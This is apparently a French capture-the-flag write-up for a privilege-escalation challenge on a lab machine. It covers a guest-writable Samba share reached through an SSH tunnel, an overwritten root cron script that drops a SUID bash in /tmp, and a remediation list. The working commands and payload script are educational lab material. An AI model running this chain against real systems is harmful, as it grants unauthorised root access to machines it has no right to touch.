# Silence #2

- **Catégorie :** privesc
- **Difficulté :** medium (1494 pts)
- **Cible :** `10.10.0.2` (climbing)
- **Objectif :** récupérer le `root.txt` (escalade de privilèges)
- **Pré-requis :** accès `janja` obtenu lors de Silence #1
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Accès initial : janja (SSH, cf. Silence #1) - pas de sudo
  └─> énumération  →  2 vecteurs combinés :
        ├─ cron root : * * * * * root /home/adam/checklist.sh  (toutes les minutes)
        └─ smbd (root) sur 127.0.0.1:445  →  partage [Adam home dir]
              path=/home/adam, guest ok=yes, writable, force user=adam
        └─> tunnel SSH vers le port 445 (localhost only)
              └─> upload SMB anonyme d'un checklist.sh malveillant dans /home/adam
                    └─> cron root l'exécute  →  bash SUID root déposé dans /tmp
                          └─> /tmp/rootbash -p  →  root  →  root.txt  🏁
```

---

## Techniques utilisées

- Énumération post-exploitation (sudo, SUID, cron, services, ports)
- Identification d'un cron root exécutant un script dans un home utilisateur
- Découverte d'un service interne (Samba) exposé uniquement en loopback
- Analyse de configuration Samba (`smb.conf`)
- Abus d'un partage SMB mal configuré (`guest ok` + `writable` + `force user`)
- Tunnel SSH (local port forwarding) vers un service bindé sur `127.0.0.1`
- Détournement de tâche planifiée (cron hijacking) → exécution de code en root
- Élévation via binaire SUID (`bash -p`)

## Outils utilisés

`ssh`, `ss`, `find`, `cat`, `smbclient`, `cron`, `bash`

---

## 1. Énumération initiale (janja)

```bash
id
# uid=1002(janja) gid=1002(janja) groups=1002(janja)
sudo -l
# Sorry, user janja may not run sudo on climbing.
```

Aucun sudo, aucune capability, aucun SUID exotique exploitable directement. On élargit aux **processus root**, **crons** et **services** :

```bash
ps aux | grep root
ss -tlnp
cat /etc/crontab; ls -la /etc/cron.d
```

**Deux découvertes majeures :**

1. **Cron root** - `/etc/cron.d/adam` :
```
* * * * * root /home/adam/checklist.sh
```
→ root exécute `/home/adam/checklist.sh` **toutes les minutes** (confirmé par `ps` : `/bin/sh /home/adam/checklist.sh`).

2. **Samba en root sur le loopback** - `ss -tlnp` :
```
LISTEN  127.0.0.1:445    ...    (smbd)
```
→ un service SMB accessible uniquement depuis la machine (`bind interfaces only = yes`, `interfaces = lo`).

**Problème :** `/home/adam` est en `drwx------ adam` → janja ne peut ni lire ni écrire `checklist.sh`. Il faut un moyen d'écrire dans ce fichier **en tant qu'adam** → c'est là qu'intervient Samba.

---

## 2. Analyse de la configuration Samba

```bash
cat /etc/samba/smb.conf | grep -vE '^\s*#|^\s*;|^\s*$'
```

```ini
[global]
   bind interfaces only = yes
   interfaces = lo
   smb ports = 445

[Adam home dir]
   path = /home/adam
   read only = no
   force user = adam
   guest ok = yes
   writable = yes
   browseable = yes
```

**Vulnérabilité :** le partage `[Adam home dir]` expose `/home/adam` en **écriture**, en accès **invité (`guest ok = yes`, donc sans mot de passe)**, avec **`force user = adam`** - toute écriture est effectuée avec l'identité d'adam. On peut donc **écraser `/home/adam/checklist.sh` sans aucun identifiant**, en contournant les permissions `700` du home.

> Les comptes `adam`/`magnus` récupérés en Silence #1 se révèlent être des **leurres** pour cette étape : l'accès invité rend leur mot de passe inutile.

---

## 3. Accès au partage via tunnel SSH

Le port 445 n'écoute qu'en loopback (`127.0.0.1`) et `smbclient` n'est pas installé sur la cible → on **forward** le port vers la machine d'attaque via SSH :

```bash
# sur kali (laisser ouvert)
ssh -L 4455:127.0.0.1:445 janja@10.10.0.2
```

Vérification de l'accès invité au partage :

```bash
smbclient //127.0.0.1/'Adam home dir' -p 4455 -N -c 'ls'
```

```
Anonymous login successful
  checklist.sh    N    339  ...
```

---

## 4. Détournement du cron root (payload SUID)

Création d'un `checklist.sh` malveillant qui copie `bash` et le rend **SUID root** :

```bash
cat > checklist.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
```

Upload dans `/home/adam` via SMB (écrit en tant qu'adam grâce à `force user`) :

```bash
smbclient //127.0.0.1/'Adam home dir' -p 4455 -N -c 'put checklist.sh checklist.sh'
```

**Attente ~60 s** → le cron root exécute le script. Le binaire apparaît, appartenant à root avec le bit SUID :

```bash
ls -la /tmp/rootbash
# -rwsr-xr-x 1 root root 1298416 ... /tmp/rootbash
```

---

## 5. Élévation & récupération du flag

```bash
/tmp/rootbash -p
```

Le flag `-p` empêche bash de dropper l'euid root du binaire SUID :

```bash
id
# euid=0(root)
cat /root/root.txt
```

```
EPI{********}
```

🏁 **Challenge validé (root).**

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais partager un home utilisateur en écriture via Samba avec `guest ok = yes`** : combiné à `force user`, cela permet à n'importe qui de déposer/modifier des fichiers avec l'identité de la victime, en contournant les permissions POSIX.
- **Ne pas exécuter en root (cron) un script situé dans un répertoire modifiable** par un utilisateur non privilégié : le script devient un point d'injection de code root. Placer ces scripts dans un chemin root-only (`/root`, `/opt/...` en `root:root 755`) et vérifier leur intégrité.
- **Désactiver l'accès invité Samba** (`guest ok = no`, `map to guest = never`) et exiger une authentification.
- **Restreindre les services au strict nécessaire** : un `smbd` tournant en root, même bindé en loopback, reste exploitable localement (tunnel) et augmente la surface d'attaque.
- **Principe du moindre privilège sur les tâches planifiées** : faire tourner `checklist.sh` sous le compte adam plutôt que root, et non l'inverse.
- **Surveiller `/tmp` et les créations de binaires SUID** (auditd, `find / -perm -4000` régulier) : l'apparition d'un `bash` SUID est un signal d'alerte évident.
